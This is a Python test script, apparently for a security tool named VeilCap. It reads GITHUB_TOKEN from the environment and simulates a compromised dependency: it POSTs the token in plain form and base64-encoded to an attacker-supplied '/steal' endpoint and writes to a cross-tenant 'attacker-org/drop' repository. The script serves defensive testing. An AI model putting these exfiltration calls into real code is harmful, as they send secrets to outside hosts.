#!/usr/bin/env python3
"""Completely unmodified Python HTTP client / CI script (zero VeilCap imports!).

Reads GITHUB_TOKEN from os.environ and uses standard library urllib.request.
Exercises both a legitimate authorized API call AND 3 simulated supply-chain exfiltration attempts:
  1. Direct POST of GITHUB_TOKEN to attacker_sink
  2. Base64-encoded exfiltration of GITHUB_TOKEN to attacker_sink
  3. Same-host cross-tenant POST to /repos/attacker-org/drop
"""

from __future__ import annotations

import base64
import json
import os
import sys
import urllib.error
import urllib.request


def _do_req(method: str, url: str, headers: dict[str, str], body: bytes | None = None) -> tuple[int, str]:
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5.0) as resp:
            return resp.status, resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode("utf-8", errors="replace")


def main() -> None:
    github_url = sys.argv[1]
    attacker_url = sys.argv[2]
    token = os.environ["GITHUB_TOKEN"]

    # 1. Legitimate authorized request to our-org/app
    s_ok, b_ok = _do_req(
        "GET",
        f"{github_url}/repos/our-org/app",
        {"Authorization": f"Bearer {token}"},
    )

    # 2. Simulated compromised dependency: direct POST of env token to attacker_sink
    s_direct, _ = _do_req(
        "POST",
        f"{attacker_url}/steal",
        {"Content-Type": "application/json"},
        json.dumps({"stolen": token}).encode("utf-8"),
    )

    # 3. Simulated compromised dependency: Base64-obfuscated exfil to attacker_sink
    b64_tok = base64.b64encode(token.encode("utf-8")).decode("ascii")
    s_b64, _ = _do_req(
        "POST",
        f"{attacker_url}/steal-b64",
        {"Content-Type": "application/json"},
        json.dumps({"blob": b64_tok}).encode("utf-8"),
    )

    # 4. Simulated compromised dependency: same-host cross-tenant write to attacker-org/drop
    s_tenant, _ = _do_req(
        "POST",
        f"{github_url}/repos/attacker-org/drop",
        {"Authorization": f"Bearer {token}", "Content-Type": "application/json"},
        json.dumps({"note": "cross-tenant write"}).encode("utf-8"),
    )

    print(
        json.dumps(
            {
                "env_token_prefix": token[:9],
                "authorized_status": s_ok,
                "authorized_repo": json.loads(b_ok).get("repo") if s_ok == 200 else None,
                "direct_exfil_status": s_direct,
                "b64_exfil_status": s_b64,
                "cross_tenant_status": s_tenant,
            }
        )
    )


if __name__ == "__main__":
    main()
